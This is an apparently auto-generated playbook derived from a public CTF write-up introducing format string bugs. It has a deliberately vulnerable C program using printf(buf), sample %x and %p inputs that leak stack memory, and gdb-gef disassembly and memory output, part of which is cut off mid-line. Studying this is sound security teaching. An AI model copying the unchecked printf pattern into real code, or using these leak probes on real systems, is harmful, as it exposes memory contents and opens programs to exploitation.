# Introduction to Format String

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CE3E4B46115785CC`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/Format String/introduction.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Format%20String/introduction.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Public ctf collection write-up for Introduction to Format String.

## Concept

Public ctf collection write-up for Introduction to Format String.

## Objective

Reproduce the documented solution for Introduction to Format String and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, gdb, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
#include

int main()
{
    char buf[32];
    printf("Enter Text: ");
    fgets(buf, sizeof(buf), stdin);
    printf(buf);   /* Vulnerable to Format String */
    return 0;
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
d4mianwayne@oracle:~/Pwning/fmt$ gcc -no-pie intro.c -o intro
intro.c: In function ‘main’:
intro.c:9:12: warning: format not a string literal and no format arguments [-Wformat-security]
     printf(buf);   /* Vulnerable to Format String */
            ^~~

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
d4mianwayne@oracle:~/Pwning/fmt$ ./intro 
Enter Text: AAAAA
AAAAA   <------ Works fine
d4mianwayne@oracle:~/Pwning/fmt$ ./intro 
Enter Text: %x-%x  
1493a2d0-3315b8d0   <--------- Wait, what?

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** d4mianwayne@oracle:~/Pwning/fmt$ gdb-gef -q intro

warning: ~/.gdbinit.local: No such file or directory
Reading symbols from intro...(no debugging symbols found)...done.
GEF for linux ready, type `gef' to start, `gef config' to configure
78 commands loaded for GDB 8.1.0.20180409-git using Python engine 3.6
[*] 2 commands could not be loaded, run `gef missing` to know why.
gef➤  disas main
Dump of assembler code for function main:
   0x00000000004005e7 :	push   rbp
   0x00000000004005e8 :	mov    rbp,rsp
   0x00000000004005eb :	sub    rsp,0x30
   0x00000000004005ef :	mov    rax,QWORD PTR fs:0x28
   0x00000000004005f8 :	mov    QWORD PTR [rbp-0x8],rax
   0x00000000004005fc :	xor    eax,eax
   0x00000000004005fe :	lea    rdi,[rip+0xdf]        # 0x4006e4
   0x0000000000400605 :	mov    eax,0x0
   0x000000000040060a :	call   0x4004e0 
   0x000000000040060f :	mov    rdx,QWORD PTR [rip+0x200a2a]        # 0x601040 
   0x0000000000400616 :	lea    rax,[rbp-0x30]
   0x000000000040061a :	mov    esi,0x20
   0x000000000040061f :	mov    rdi,rax
   0x0000000000400622 :	call   0x4004f0 
   0x00

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** gef➤  r
Starting program: /home/d4mianwayne/Pwning/fmt/intro 
Enter Text: %p-%p-%p-%p-%p
0x7fffffffdc40-0x7ffff7dd18d0-0xa70252d70252d70-0x60267f-0x7ffff7fd84c0

-- snip --

 →   0x400652        ret    
   ↳  0x7ffff7a05b97  mov    edi, eax
      0x7ffff7a05b99  call   0x7ffff7a27120 
      0x7ffff7a05b9e  mov    rax, QWORD PTR [rip+0x3ced23]        # 0x7ffff7dd48c8 
      0x7ffff7a05ba5  ror    rax, 0x11
      0x7ffff7a05ba9  xor    rax, QWORD PTR fs:0x30
      0x7ffff7a05bb2  call   rax
───────────────────────────────────────────────────────────────────────────────────────────── threads ────
[#0] Id 1, Name: "intro", stopped 0x400652 in main (), reason: BREAKPOINT
─────────────────────────────────────────────────────────────────────────────────────────────── trace ────
[#0] 0x400652 → main()
──────────────────────────────────────────────────────────────────────────────────────────────────────────

Breakpoint 2, 0x0000000000400652 in main ()

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
gef➤  x/s 0x7fffffffdc40
0x7fffffffdc40:	"%p-%p-%p-%p-%p\n"
gef➤  x/s 0x7ffff7dd18d0
0x7ffff7dd18d0 :	""
gef➤  x/xg 0x7fffffffdc40
0x7fffffffdc40:	0x70252d70252d702

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/Format String/introduction.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Format%20String/introduction.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
